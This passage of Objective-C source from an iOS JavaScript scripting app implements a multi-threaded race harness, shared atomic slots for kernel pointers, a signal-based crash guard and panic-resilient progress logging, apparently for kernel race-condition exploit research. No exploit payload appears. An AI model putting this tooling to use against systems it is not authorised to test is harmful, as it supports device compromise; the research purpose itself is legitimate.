            gGuardInHandler = 0;   /* 新一次执行：允许再兜 */          \
            gGuardThread = (uintptr_t)pthread_self();                \
            gGuardArmed = 1;                                         \
            (dst) = sigsetjmp(gGuardJmp, 1);  /* 1 = 连信号掩码一起存/恢复 */ \
            if ((dst) != 0) gGuardArmed = 0;  /* 仅跳回时撤；正常执行期间保持布防 */ \
        }                                                            \
    } while (0)
#define RY_GUARD_DISARM() do { gGuardArmed = 0; gGuardThread = 0; } while (0)

// ============================================================
//  V2.4.9 Stage2 竞态 harness（RACE_plan_v2 · 方案A：JS 线程桥）—— 批次注册表版
//  ------------------------------------------------------------
//  threadSpawn(fnBodyStr, nWorkers) -> {ok,threads,threadIds,batch}
//    · 每次 spawn = 一个批次（batch 号全 seq 递增）；每 worker 独立 JSContext + 全套原语
//    · 起跑闸（每批独立）：worker 就绪报 ready，最后一名 cond_broadcast 放行全员
//    · worker 各布崩溃检查点（兜底状态已 __thread 化）：
//      worker 内 SIGSEGV → 该线程返回 {guarded:true,guardSignal,guardAddr}，进程存活
//    · worker 内可用：raceBarrier(n)（会合）、raceSharedSet/Get、raceSlotSet/Get、
//      raceAtomicAdd/Cas、threadProgress(obj)（进度落盘）、threadStopFlag()（协作停）
//  threadJoin(timeoutMs[, batchId]) -> {ok,batches,done,stillRunning,results:[{batch,thread,guarded,result}]}
//    · V2.4.9：不传 batchId = 收割**全部**未收割批次（旧版只能 join 最后一批）；
//      部分收割可再次 join 补收；整批收齐自动回收槽位（8 槽循环复用）
//  ❌ 兜不住：内核 panic（RACE 计划已接受；autorun 自启恢复机制承接）
//  ⚠ raceBarrier 是全局单份：多批次并发时仅供其中一批使用（其余批次别调）
// ============================================================

// 失败路径也放行（否则其他 worker 在 cond_wait 上挂死到 join 超时）
static void raceGateReleaseAll(RYRaceBatch *b) {
    pthread_mutex_lock(&b->gateLock);
    atomic_store(&b->go, 1);
    pthread_cond_broadcast(&b->gateCond);
    pthread_mutex_unlock(&b->gateLock);
}

static void *raceWorker(void *p) {
    gTlsInWorker = 1;                   // V2.4.12：worker 内禁 threadJoin（见 raceThreadJoinNative）
    RYRaceArg *arg = (RYRaceArg *)p;
    RYRaceBatch *b = arg->b;
    int idx = arg->idx;
    NSString *body = arg->body;
    arg->body = nil;                    // ARC 释放结构体里的强引用
    free(arg);
    @autoreleasepool {
        // ★ sigaltstack 是 per-thread 的：主线程装的不覆盖 worker，这里补一份
        static __thread void *wAltStk;
        if (!wAltStk) {
            wAltStk = malloc(64 * 1024);
            if (wAltStk) {
                stack_t ss; ss.ss_sp = wAltStk; ss.ss_size = 64 * 1024; ss.ss_flags = 0;
                sigaltstack(&ss, NULL);   // 装不上也不致命
            }
        }
        int gsig = 0;
        RY_GUARD_ARM(gsig);             // 线程本地检查点（★ 本帧，宏展开就是本层栈）
        if (gsig != 0) {                // 从信号跳回：worker 被兜底拦下
            raceGateReleaseAll(b);      // 没等到起跑就崩了也要放行同伴
            b->results[idx] = [NSString stringWithFormat:
                @"{\"ok\":false,\"guarded\":true,\"guardSignal\":%d,\"guardAddr\":\"0x%llx\",\"thread\":%d}",
                gsig, (unsigned long long)RYGuardLastAddr(), idx];
            atomic_store(&b->guarded[idx], 1);
            atomic_store(&b->done[idx], 1);
            return NULL;
        }

        NSMutableString *out = [NSMutableString string];   // 线程本地 print 缓冲
        NSString *ret = nil;
        @try {
            JSContext *ctx = [[JSContext alloc] init];
            ctx[@"__threadId"] = @(idx);                 // 批内序号 0..n-1（分角色用）
            ctx[@"__threadBatch"] = @(b->id);            // V2.4.9 批次号
            ctx.exceptionHandler = ^(JSContext *c, JSValue *e) {
                [out appendFormat:@"[JS Error] %@\n", [e description]];
            };
            ctx[@"print"] = ^(id a) {
                NSMutableArray *parts = [NSMutableArray array];
                if ([a isKindOfClass:[NSArray class]]) { for (id x in a) [parts addObject:[x description]]; }
                else if (a && ![a isKindOfClass:[NSNull class]]) [parts addObject:[a description]];
                [out appendFormat:@"%@\n", [parts componentsJoinedByString:@" "]];
            };
            installPrimitives(ctx);     // worker 拿全套原语（含闸门包装）

            // ★ 起跑闸（每批独立）：context/原语全部就绪后才报 ready；最后一名到齐即
            //   cond_broadcast 放行全员 —— 开跑时刻对齐到"全部就绪"之后（毫秒级偏差消除）。
            pthread_mutex_lock(&b->gateLock);
            int rdy = atomic_fetch_add(&b->ready, 1) + 1;
            if (rdy >= atomic_load(&b->target)) {
                atomic_store(&b->go, 1);
                pthread_cond_broadcast(&b->gateCond);
            } else {
                while (!atomic_load(&b->go))
                    pthread_cond_wait(&b->gateCond, &b->gateLock);
            }
            pthread_mutex_unlock(&b->gateLock);

            JSValue *res = [ctx evaluateScript:body];
            if (res && ![res isUndefined]) ret = [res description];
        } @catch (NSException *e) {
            raceGateReleaseAll(b);      // setup/执行异常同样放行同伴
            ret = [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"[thread exception] %@\"}",
                   [e.reason stringByReplacingOccurrencesOfString:@"\"" withString:@"'"]];
        }
        if (!ret) ret = @"null";
        if ([out length]) ret = [ret stringByAppendingFormat:@"\n%@", out];
        b->results[idx] = ret;
        atomic_store(&b->done[idx], 1);
        RY_GUARD_DISARM();
    }
    return NULL;
}

static NSString *raceThreadSpawnNative(NSString *body, NSNumber *nw) {
    if (![body isKindOfClass:[NSString class]] || !body.length)
        return @"{\"ok\":false,\"error\":\"[threadSpawn error] fnBodyStr must be a non-empty JS string  |  签名: threadSpawn(fnBodyStr, nWorkers 1..8)\"}";
    int n = [nw isKindOfClass:[NSNumber class]] ? (int)[nw intValue] : 2;
    if (n < 1) n = 1;
    if (n > 8) n = 8;
    atomic_store(&gRaceStop, 0);
    atomic_store(&gRBCount, 0); atomic_store(&gRBGen, 0);

    // 找空闲批次槽（未用即空闲）
    RYRaceBatch *b = NULL;
    for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
        if (!gBatches[i].used) { b = &gBatches[i]; break; }
    }
    if (!b)
        return @"{\"ok\":false,\"error\":\"[threadSpawn error] 8 个批次槽占满——先 threadJoin 回收旧批次（spawn 后不 join 的批次会一直占槽）\"}";

    // 复用槽：先销毁旧同步对象再重初始化
    if (b->gateInited) {
        pthread_mutex_destroy(&b->gateLock);
        pthread_cond_destroy(&b->gateCond);
        b->gateInited = 0;
    }
    pthread_mutex_init(&b->gateLock, NULL);
    pthread_cond_init(&b->gateCond, NULL);
    b->gateInited = 1;
    b->used = 1; b->joined = 0;
    b->id = ++gBatchSeq;
    b->n = n;
    atomic_store(&b->ready, 0); atomic_store(&b->target, n); atomic_store(&b->go, 0);
    for (int i = 0; i < RY_RACE_MAXW; i++) {
        atomic_store(&b->done[i], 0);
        atomic_store(&b->guarded[i], 0);
        atomic_store(&b->taken[i], 0);
        b->results[i] = nil;
    }
    for (int i = 0; i < n; i++) {
        RYRaceArg *arg = malloc(sizeof(RYRaceArg));
        if (!arg) {
            raceGateReleaseAll(b);   // 放行已创建的同伴，它们正常跑完可收割
            return [NSString stringWithFormat:
                @"{\"ok\":false,\"error\":\"[threadSpawn error] alloc failed at %d\",\"batch\":%d}", i, b->id];
        }
        arg->b = b;
        arg->idx = i;
        arg->body = body;
        pthread_t t;
        if (pthread_create(&t, NULL, raceWorker, arg) != 0) {
            arg->body = nil; free(arg);
            // 槽位标记 spawn-failed：批次保持"必然可收割"，不泄漏
            b->results[i] = [NSString stringWithFormat:
                @"{\"ok\":false,\"error\":\"[threadSpawn error] pthread_create failed at %d\"}", i];
            atomic_store(&b->done[i], 1);
            continue;
        }
        pthread_detach(t);
    }
    NSMutableString *ids = [NSMutableString string];
    for (int i = 0; i < n; i++) [ids appendFormat:@"%@%d", (i ? @"," : @""), i];
    return [NSString stringWithFormat:
        @"{\"ok\":true,\"threads\":%d,\"threadIds\":[%@],\"batch\":%d}", n, ids, b->id];
}

static NSString *raceThreadJoinNative(NSNumber *timeoutMs, NSNumber *batchId) {
    if (gTlsInWorker)
        return @"{\"ok\":false,\"error\":\"[threadJoin error] 不能在 worker 内调用：会把批次表整批收割+回收，主脚本就再也 join 不到（V2.4.12 起 worker 内直接拒绝）。worker 的结果由主脚本 threadJoin 收割\"}";
    double tmo = [timeoutMs isKindOfClass:[NSNumber class]] ? [timeoutMs doubleValue] : 60000;
    if (tmo <= 0 || tmo > 600000) tmo = 60000;   // 上限 10 分钟防呆
    int wantBatch = [batchId isKindOfClass:[NSNumber class]] ? (int)[batchId intValue] : -1;  // -1 = 全部未收割批次
    NSDate *t0 = [NSDate date];
    for (;;) {
        BOOL all = YES;
        for (int i = 0; i < RY_RACE_MAXBATCH && all; i++) {
            RYRaceBatch *b = &gBatches[i];
            if (!b->used || b->joined) continue;
            if (wantBatch >= 0 && b->id != wantBatch) continue;
            for (int k = 0; k < b->n; k++)
                if (!atomic_load(&b->done[k])) { all = NO; break; }
        }
        if (all) break;
        if (-[t0 timeIntervalSinceNow] * 1000.0 >= tmo) {
            // 超时：把目标批次里还卡在起跑闸上的放行，别悬挂
            for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
                RYRaceBatch *b = &gBatches[i];
                if (b->used && !b->joined && (wantBatch < 0 || b->id == wantBatch))
                    raceGateReleaseAll(b);
            }
            break;
        }
        usleep(10000);
    }
    // 收割：done 且未 taken 的结果；整批收齐才回收槽位（部分收割可再次 join 补收）
    int doneCnt = 0, nBatches = 0;
    NSMutableArray *results = [NSMutableArray array];
    NSMutableArray *running = [NSMutableArray array];
    for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
        RYRaceBatch *b = &gBatches[i];
        if (!b->used || b->joined) continue;
        if (wantBatch >= 0 && b->id != wantBatch) continue;
        nBatches++;
        BOOL allTaken = YES;
        for (int k = 0; k < b->n; k++) {
            if (atomic_load(&b->done[k]) && !atomic_load(&b->taken[k])) {
                doneCnt++;
                atomic_store(&b->taken[k], 1);
                [results addObject:@{@"batch": @(b->id), @"thread": @(k),
                                     @"guarded": @(atomic_load(&b->guarded[k]) ? YES : NO),
                                     @"result": (b->results[k] ?: [NSNull null])}];
            }
            if (!(atomic_load(&b->done[k]) && atomic_load(&b->taken[k]))) {
                allTaken = NO;
                [running addObject:@{@"batch": @(b->id), @"thread": @(k)}];
            }
        }
        if (allTaken) {
            for (int k = 0; k < RY_RACE_MAXW; k++) b->results[k] = nil;
            if (b->gateInited) {
                pthread_mutex_destroy(&b->gateLock);
                pthread_cond_destroy(&b->gateCond);
                b->gateInited = 0;
            }
            b->joined = 1;
            b->used = 0;             // 槽位回收，供下次 spawn 复用
        }
    }
    if (nBatches == 0) {
        // V2.4.12：空结果不再静默——之前 {done:0,batches:0} 完全看不出原因（threadJoin 回归的盲区）
        if (wantBatch >= 0) {
            NSMutableString *act = [NSMutableString string];
            for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
                RYRaceBatch *b2 = &gBatches[i];
                if (b2->used && !b2->joined)
                    [act appendFormat:@"%@%d", (act.length ? @"," : @""), b2->id];
            }
            if (!act.length) [act appendString:@"（无活跃批次）"];
            return [NSString stringWithFormat:
                @"{\"ok\":false,\"error\":\"[threadJoin error] 没有批次号为 %d 的活跃批次——当前活跃: %@。检查参数序（正确: threadJoin(timeoutMs, batchId)，别把 batch 放第一位）或用 threadBatches() 对表\",\"seq\":%d}",
                wantBatch, act, gBatchSeq];
        }
        return @"{\"ok\":false,\"batches\":0,\"done\":0,\"hint\":\"没有活跃批次（已全部收割或从未 spawn）——用 threadBatches() 对表；若 worker 内调过 threadJoin 会被拒绝并留错误在 worker 结果里\"}";
    }
    NSDictionary *d = @{@"ok": @YES, @"batches": @(nBatches), @"done": @(doneCnt),
                        @"stillRunning": running, @"results": results};
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding]
              : @"{\"ok\":false,\"error\":\"serialize failed\"}";
}

// V2.4.12 调试原语（threadBatches）：dump 批次注册表原始状态
//   用途：spawn 返回的 batch 在 join 侧"看不到"时当场对账（used/joined/id/n/ready/done/taken 逐槽列出）
static NSString *raceThreadBatchesNative(void) {
    NSMutableString *s = [NSMutableString stringWithString:@"{\"ok\":true,\"seq\":"];
    [s appendFormat:@"%d,\"batches\":[", gBatchSeq];
    int first = 1;
    for (int i = 0; i < RY_RACE_MAXBATCH; i++) {
        RYRaceBatch *b = &gBatches[i];
        int doneCnt = 0, takenCnt = 0;
        for (int k = 0; k < RY_RACE_MAXW; k++) {
            if (atomic_load(&b->done[k])) doneCnt++;
            if (atomic_load(&b->taken[k])) takenCnt++;
        }
        if (!first) [s appendString:@","];
        first = 0;
        [s appendFormat:@"{\"slot\":%d,\"used\":%d,\"joined\":%d,\"id\":%d,\"n\":%d,\"ready\":%d,\"done\":%d,\"taken\":%d}",
            i, b->used, b->joined, b->id, b->n,
            atomic_load(&b->ready), doneCnt, takenCnt];
    }
    [s appendString:@"]}"];
    return s;
}

// 通用会合点（worker 体里用）：n 个参与者全到齐才一起放行（sense-reversing，可多轮）
static NSString *raceBarrierNative(NSNumber *n) {
    int need = [n isKindOfClass:[NSNumber class]] ? (int)[n intValue] : 0;
    if (need < 1 || need > 8)
        return @"{\"ok\":false,\"error\":\"[raceBarrier error] n must be 1..8\"}";
    int mygen = atomic_load(&gRBGen);
    int c = atomic_fetch_add(&gRBCount, 1) + 1;
    if (c >= need) {
        atomic_store(&gRBCount, 0);
        atomic_fetch_add(&gRBGen, 1);   // 最后一人到齐 → 升代 → 全员放行
    } else {
        while (atomic_load(&gRBGen) == mygen) sched_yield();
    }
    return @"{\"ok\":true}";
}

// 进度落盘：覆盖写 Documents/race_progress.json（防内核 panic 丢数据，autorun 恢复后可读）
static NSString *raceProgressNative(NSDictionary *obj) {
    NSDictionary *d = [obj isKindOfClass:[NSDictionary class]] ? obj : @{};
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    if (!jd) return @"{\"ok\":false,\"error\":\"[threadProgress error] obj not serializable\"}";
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSString *fp = [(docs.firstObject ?: NSTemporaryDirectory()) stringByAppendingPathComponent:@"race_progress.json"];
    if (![jd writeToFile:fp atomically:YES])
        return @"{\"ok\":false,\"error\":\"[threadProgress error] write failed\"}";
    return @"{\"ok\":true}";
}

// 跨线程共享槽（只收 NSString/NSNumber）：线程 A 发布 conn handle，线程 B 轮询取用
static NSString *raceSharedSetNative(NSString *key, id val) {
    if (![key isKindOfClass:[NSString class]] || !key.length)
        return @"{\"ok\":false,\"error\":\"[raceSharedSet error] key must be non-empty string\"}";
    pthread_mutex_lock(&gSharedLock);
    if (!gSharedMap) gSharedMap = [NSMutableDictionary dictionary];
    if (!val || [val isKindOfClass:[NSNull class]]) {
        [gSharedMap removeObjectForKey:key];
    } else {
        if ([val isKindOfClass:[NSString class]] || [val isKindOfClass:[NSNumber class]])
            gSharedMap[key] = val;
        else
            gSharedMap[key] = [val description];   // 其它类型降级为描述串
    }
    pthread_mutex_unlock(&gSharedLock);
    return @"{\"ok\":true}";
}

static NSString *raceSharedGetNative(NSString *key) {
    if (![key isKindOfClass:[NSString class]] || !key.length) return @"null";
    pthread_mutex_lock(&gSharedLock);
    id v = gSharedMap[key];
    pthread_mutex_unlock(&gSharedLock);
    if (!v) return @"null";
    if ([v isKindOfClass:[NSString class]])
        return [NSString stringWithFormat:@"\"%@\"",
                [(NSString *)v stringByReplacingOccurrencesOfString:@"\"" withString:@"\\\""]];
    return [v description];   // NSNumber → JS number
}

// ============================================================
//  V2.4.5 共享原子槽（16 × 64bit）：跨线程 handle 传递不再靠字符串编码，
//  且给 worker 提供无锁协作原语。JS number 只有 53 位精度 → 64 位值
//  （内核指针/句柄）一律 "0x…" hex 串进出，槽内原生 uint64 无损。
// ============================================================
static int raceParseU64(id v, unsigned long long *out) {
    if ([v isKindOfClass:[NSNumber class]]) { *out = [v unsignedLongLongValue]; return 1; }
    if ([v isKindOfClass:[NSString class]]) {
        NSString *s = [(NSString *)v stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceCharacterSet]];
        if (![s hasPrefix:@"0x"] && ![s hasPrefix:@"0X"]) return 0;
        return sscanf([s UTF8String], "0x%llx", out) == 1;
    }
    return 0;
}

static NSString *raceSlotSetNative(NSNumber *idx, id val) {
    int i = [idx intValue];
    if (i < 0 || i >= 16) return @"{\"ok\":false,\"error\":\"[raceSlotSet error] idx must be 0..15\"}";
    unsigned long long u = 0;
    if (!raceParseU64(val, &u))
        return @"{\"ok\":false,\"error\":\"[raceSlotSet error] val must be number or \\\"0x…\\\" hex (64 位值用 hex 串，JS number 只保 53 位)\"}";
    atomic_store(&gRaceSlots[i], u);
    return [NSString stringWithFormat:@"{\"ok\":true,\"slot\":%d,\"value\":\"0x%llx\"}", i, u];
}

static NSString *raceSlotGetNative(NSNumber *idx) {
    int i = [idx intValue];
    if (i < 0 || i >= 16) return @"{\"ok\":false,\"error\":\"[raceSlotGet error] idx must be 0..15\"}";
    unsigned long long u = atomic_load(&gRaceSlots[i]);
    return [NSString stringWithFormat:@"{\"ok\":true,\"slot\":%d,\"value\":\"0x%llx\"}", i, u];
}

static NSString *raceAtomicAddNative(NSNumber *idx, id delta) {
    int i = [idx intValue];
    if (i < 0 || i >= 16) return @"{\"ok\":false,\"error\":\"[raceAtomicAdd error] idx must be 0..15\"}";
    unsigned long long d = 0;
    if (!raceParseU64(delta, &d))
        return @"{\"ok\":false,\"error\":\"[raceAtomicAdd error] delta must be number or \\\"0x…\\\" hex\"}";
    unsigned long long old = atomic_fetch_add(&gRaceSlots[i], d);
    return [NSString stringWithFormat:@"{\"ok\":true,\"slot\":%d,\"old\":\"0x%llx\",\"now\":\"0x%llx\"}",
            i, old, old + d];
}

static NSString *raceAtomicCasNative(NSNumber *idx, id expect, id swap) {
    int i = [idx intValue];
    if (i < 0 || i >= 16) return @"{\"ok\":false,\"error\":\"[raceAtomicCas error] idx must be 0..15\"}";
    unsigned long long e = 0, s = 0;
    if (!raceParseU64(expect, &e) || !raceParseU64(swap, &s))
        return @"{\"ok\":false,\"error\":\"[raceAtomicCas error] expect/swap must be number or \\\"0x…\\\" hex\"}";
    unsigned long long old = atomic_load(&gRaceSlots[i]);
    BOOL swapped = atomic_compare_exchange_strong(&gRaceSlots[i], &old, s);
    return [NSString stringWithFormat:@"{\"ok\":true,\"slot\":%d,\"swapped\":%@,\"old\":\"0x%llx\",\"now\":\"0x%llx\"}",
            i, swapped ? @"true" : @"false", old, atomic_load(&gRaceSlots[i])];
}

// ============================================================
//  V2.4.5 自动多轮：raceRounds(fnBodyStr, nWorkers, rounds, timeoutMs)
//  逐轮 threadSpawn→threadJoin，聚合每轮结果；槽跨轮保留（累计器）。
//  纪律：某轮超时仍有 worker 未完 → 停（避免悬挂放大）；某轮 guarded 命中
//  → 停（命中线索，降 iters 复现，别把污染面跑大）。
//  返回 {ok,rounds,ran,totalGuarded,earlyStop,rounds:[{round,done,guarded,stillRunning,results}]}
// ============================================================
static NSString *raceRoundsNative(NSString *body, NSNumber *nw, NSNumber *rounds, NSNumber *timeoutMs) {
    if (![body isKindOfClass:[NSString class]] || !body.length)
        return @"{\"ok\":false,\"error\":\"[raceRounds error] fnBodyStr must be a non-empty JS string  |  签名: raceRounds(fnBodyStr, nWorkers, rounds, timeoutMs)\"}";
    int n = [nw isKindOfClass:[NSNumber class]] ? (int)[nw intValue] : 2;
    if (n < 1) n = 1;  if (n > 8) n = 8;
    int rc = [rounds isKindOfClass:[NSNumber class]] ? (int)[rounds intValue] : 1;
    if (rc < 1) rc = 1;  if (rc > 100) rc = 100;
    double tmo = [timeoutMs isKindOfClass:[NSNumber class]] ? [timeoutMs doubleValue] : 60000;
    if (tmo <= 0 || tmo > 600000) tmo = 600000;   // 1e6+ iters 单轮可能很久，默认放宽到 10 分钟
    NSMutableArray *detail = [NSMutableArray array];
    int ran = 0, totalGuarded = 0; BOOL earlyStop = NO; NSString *stopReason = nil;
    for (int r = 0; r < rc; r++) {
        NSString *sp = raceThreadSpawnNative(body, @(n));
        NSDictionary *spd = [NSJSONSerialization JSONObjectWithData:
                             [(NSString *)sp dataUsingEncoding:NSUTF8StringEncoding] options:0 error:NULL];
        if (![spd[@"ok"] boolValue]) { earlyStop = YES; stopReason = sp; break; }
        NSString *jr = raceThreadJoinNative(@(tmo), nil);   // 收割本轮批次（全量模式即可）
        NSDictionary *jd = [NSJSONSerialization JSONObjectWithData:
                            [(NSString *)jr dataUsingEncoding:NSUTF8StringEncoding] options:0 error:NULL];
        if (!jd) { earlyStop = YES; stopReason = @"[raceRounds] join 结果不可解析"; break; }
        ran++;
        int g = 0;
        for (NSDictionary *res in jd[@"results"]) if ([res[@"guarded"] boolValue]) g++;
        totalGuarded += g;
        [detail addObject:@{@"round": @(r), @"done": jd[@"done"] ?: @(0),
                            @"guarded": @(g), @"stillRunning": jd[@"stillRunning"] ?: @[],
                            @"results": jd[@"results"] ?: @[]}];
        if ([jd[@"stillRunning"] count] > 0) { earlyStop = YES; stopReason = @"[raceRounds] 本轮超时仍有 worker 未完 → 停"; break; }
        if (g > 0) { earlyStop = YES; stopReason = [NSString stringWithFormat:@"[raceRounds] 第 %d 轮 guarded 命中 → 停（降 iters 复现）", r]; break; }
    }
    NSDictionary *d = @{@"ok": @YES, @"rounds": @(rc), @"ran": @(ran),
                        @"totalGuarded": @(totalGuarded), @"earlyStop": @(earlyStop),
                        @"stopReason": stopReason ?: [NSNull null], @"detail": detail};
    NSData *jd2 = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    return jd2 ? [[NSString alloc] initWithData:jd2 encoding:NSUTF8StringEncoding]
               : @"{\"ok\":false,\"error\":\"serialize failed\"}";
}

static void RunCode(UIViewController *from, NSString *code) {
    if (!from) return;
    // ★ 修回归（V2.2.1 把资源管理器从弹窗改成**外壳内嵌面板**之后留下的）：
    //   内嵌面板没有 navigationController，而旧代码这里直接 `return` ——
    //   于是"在资源管理器里点脚本运行"什么都不发生（不弹输出页、也没任何提示）。
    //   现在两条路都通：有导航栈就 push（经典控制台），没有就**模态弹出**同一个输出页。
    OutputVC *ovc = [[OutputVC alloc] init];
    if (from.navigationController) {
        [from.navigationController pushViewController:ovc animated:YES];
    } else {
        UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:ovc];
        nav.modalPresentationStyle = UIModalPresentationFullScreen;
        [from presentViewController:nav animated:YES completion:nil];
    }
    if (!gOutBuf) gOutBuf = [NSMutableString string];
    dispatch_async(dispatch_get_global_queue(DISPATCH_QUEUE_PRIORITY_DEFAULT, 0), ^{
        @autoreleasepool {
            // V2.4.6 脚本级权限作用域：入口一次性确认，出口（含兜底路径）清除
            [[RYPermLog shared] beginScriptScope:code];
            // ★ 崩溃兜底（V2.2.6）：终端 / 资源管理器跑脚本也套检查点（块体就是本层栈帧）
            int guardedSig = 0;
            RY_GUARD_ARM(guardedSig);
            if (guardedSig != 0) {
                [[RYPermLog shared] endScriptScope];   // 作用域随脚本一起结束
                NSString *what = [NSString stringWithFormat:
                        @"\n[崩溃兜底] 该脚本触发信号 %d（%s）@ 0x%llx（原语 %s）—— 已拦截，**进程存活**。\n"
                         "  ⚠ 本次执行被掀栈，状态可能不干净；行为异常就重启 App。\n"
                         "  ⚠ 内核 panic / 看门狗兜不住。想真崩（pid 差分定位）先跑 crashGuardSet(0)；详情 crashGuardStatus()。\n",
                        guardedSig, strsignal(guardedSig), RYGuardLastAddr(), RYGuardLastPrim()];
                dispatch_async(dispatch_get_main_queue(), ^{
                    if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:what];
                    else [gOutBuf appendString:what];
                    NSString *done = @"\n=== 执行完成（已兜底，进程存活）===\n";
                    if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:done];
                    else [gOutBuf appendString:done];
                    NSString *finalOut = gOutTV ? [gOutTV.text copy] : [gOutBuf copy];
                    if (gRunCompletion) { void (^cb)(NSString *) = gRunCompletion; gRunCompletion = nil; cb(finalOut); }
                });
                return;
            }
            [gOutBuf setString:@""];
            JSContext *ctx = [[JSContext alloc] init];
            ctx.exceptionHandler = ^(JSContext *c, JSValue *e) {
                NSString *m = [e description];
                dispatch_async(dispatch_get_main_queue(), ^{
                    if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:[@"[JS Error] " stringByAppendingString:m]];
                    else [gOutBuf appendFormat:@"[JS Error] %@\n", m];
                });
            };
            // 流式 print：实时 append 到输出页；输出页未建好时先缓冲
            ctx[@"print"] = ^(id arg) {
                NSMutableArray *parts = [NSMutableArray array];
                if ([arg isKindOfClass:[NSArray class]]) { for (id a in arg) [parts addObject:[a description]]; }
                else if (arg != nil && ![arg isEqual:[NSNull null]]) { [parts addObject:[arg description]]; }
                NSString *line = [NSString stringWithFormat:@"%@\n", [parts componentsJoinedByString:@" "]];
                dispatch_async(dispatch_get_main_queue(), ^{
                    if (gOutTV) {
                        gOutTV.text = [gOutTV.text stringByAppendingString:line];
                        NSRange r = NSMakeRange(gOutTV.text.length, 0);
                        [gOutTV scrollRangeToVisible:r];
                    } else { [gOutBuf appendString:line]; }
                });
            };
            [ctx evaluateScript:@"var console={log:function(){print.apply(null,arguments);},error:function(){print.apply(null,arguments);},info:function(){print.apply(null,arguments);},warn:function(){print.apply(null,arguments);}};"];
            installPrimitives(ctx);                 // 终端/文件/XPC/V3 原语
            loadBridgeFiles(ctx);                   // 桥（含单桥开关）
            NSString *eng = loadEngineSource();     // 可编辑执行引擎（热重载）
            if (eng && [eng length]) [ctx evaluateScript:eng];
            JSValue *runFn = ctx[@"RYC_RUN"];
            JSValue *res = nil;
            if (runFn && ![runFn isUndefined]) res = [runFn callWithArguments:@[code ?: @""]];
            else res = [ctx evaluateScript:code];
            if (ctx.exception) {
                // 已由 exceptionHandler 处理
            } else if (res && ![res isUndefined]) {
                NSString *out = [NSString stringWithFormat:@"\n=> %@\n", [res description]];
                dispatch_async(dispatch_get_main_queue(), ^{
                    if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:out]; else [gOutBuf appendString:out];
                });
            }
            RY_GUARD_DISARM();   // 正常跑完撤检查点（之后崩溃恢复"真崩"老行为）
            [[RYPermLog shared] endScriptScope];   // V2.4.6 作用域随脚本结束
            dispatch_async(dispatch_get_main_queue(), ^{
                NSString *done = @"\n=== 执行完成 ===\n";
                if (gOutTV) gOutTV.text = [gOutTV.text stringByAppendingString:done]; else [gOutBuf appendString:done];
                NSString *finalOut = gOutTV ? [gOutTV.text copy] : [gOutBuf copy];
                if (gRunCompletion) { void (^cb)(NSString *) = gRunCompletion; gRunCompletion = nil; cb(finalOut); }
            });
        }
    });
}

// ---- Autorun 专用：独立 ctx 执行用户代码并捕获输出，返回 JSON ----
// 与 RunCode 的区别：①print 不写 UI，而是收进数组回传；②异常/返回值都结构化
// 注意：本函数由 Autorun 的连接线程调用（与 RunCode 一样跑在后台线程），不碰主线程。
// 把 JS 异常整理成可读文本（Bug 3）：name + message + stack 前 20 行。
// 以前只丢一行 description，调用方看不出是 SyntaxError 还是 TypeError、也拿不到行号。
static NSString *rycExceptionText(JSValue *e, NSString *stage) {
    if (e == nil) return [NSString stringWithFormat:@"[%@] (nil exception)", stage ?: @"JS"];
    JSValue *nv = [e objectForKeyedSubscript:@"name"];
    JSValue *mv = [e objectForKeyedSubscript:@"message"];
    JSValue *sv = [e objectForKeyedSubscript:@"stack"];
    NSString *nm  = (nv && ![nv isUndefined] && ![nv isNull]) ? [nv toString] : nil;
    NSString *msg = (mv && ![mv isUndefined] && ![mv isNull]) ? [mv toString] : nil;
    NSString *stk = (sv && ![sv isUndefined] && ![sv isNull]) ? [sv toString] : nil;
    if (nm.length == 0)  nm  = @"Error";
    if (msg.length == 0) msg = [e description] ?: @"?";
    NSMutableString *out = [NSMutableString stringWithFormat:@"[%@ %@] %@", stage ?: @"JS", nm, msg];
    if (stk.length) {
        NSArray *lines = [stk componentsSeparatedByString:@"\n"];
        NSUInteger n = MIN(lines.count, (NSUInteger)20);
        for (NSUInteger i = 0; i < n; i++) [out appendFormat:@"\n    %@", lines[i]];
    }
    return out;
}

// ---- 通用流式执行器（Terminal / Autorun 共用同一条执行路径）----
void RYExecStream(NSString *code, void (^onLine)(NSString *line),
                  void (^onDone)(NSString *result, NSString *error, double ms)) {
    volatile double t0 = [[NSDate date] timeIntervalSince1970];   // volatile：longjmp 回来后还要用它算耗时
    NSMutableArray *errs = [NSMutableArray array];

    // V2.4.6 脚本级权限作用域：入口一次性确认（扫描被禁命令 → 弹一次窗），出口清除
    [[RYPermLog shared] beginScriptScope:code];

    // ★★ 崩溃兜底检查点（V2.2.6）：布在**当前线程**（Autorun 连接线程 / Terminal 主线程），
    //    且必须布在**本层栈帧**（宏里直接展开 sigsetjmp）。本线程随后若发生 SIGSEGV 等，
    //    信号处理器会 siglongjmp 回这里 → 这次执行以"触发崩溃，已兜底"返回，App 不死。
    int guardedSig = 0;
    RY_GUARD_ARM(guardedSig);
    if (guardedSig != 0) {
        // 刚从信号里跳回来：这次执行是**被掀栈**结束的，直接就地收尾（不再碰 JSC / 不建新 ctx）
        [[RYPermLog shared] endScriptScope];   // 作用域随脚本一起结束（别泄漏给下个脚本）
        NSString *what = [NSString stringWithFormat:
                @"[崩溃兜底] 该操作触发信号 %d（%s）@ 0x%llx，已被拦截 —— **进程存活**。\n"
                 "  崩时原语: %s\n"
                 "  ⚠ 本次执行是中途被掀栈的，状态可能不干净（锁/内存/JSC）。若后续行为异常，重启 App 即可复位。\n"
                 "  ⚠ 兜底只覆盖用户态信号崩溃；内核 panic / 看门狗卡死抓不到。想让它真崩（用 pid 差分定位）就先跑 crashGuardSet(0)。\n"
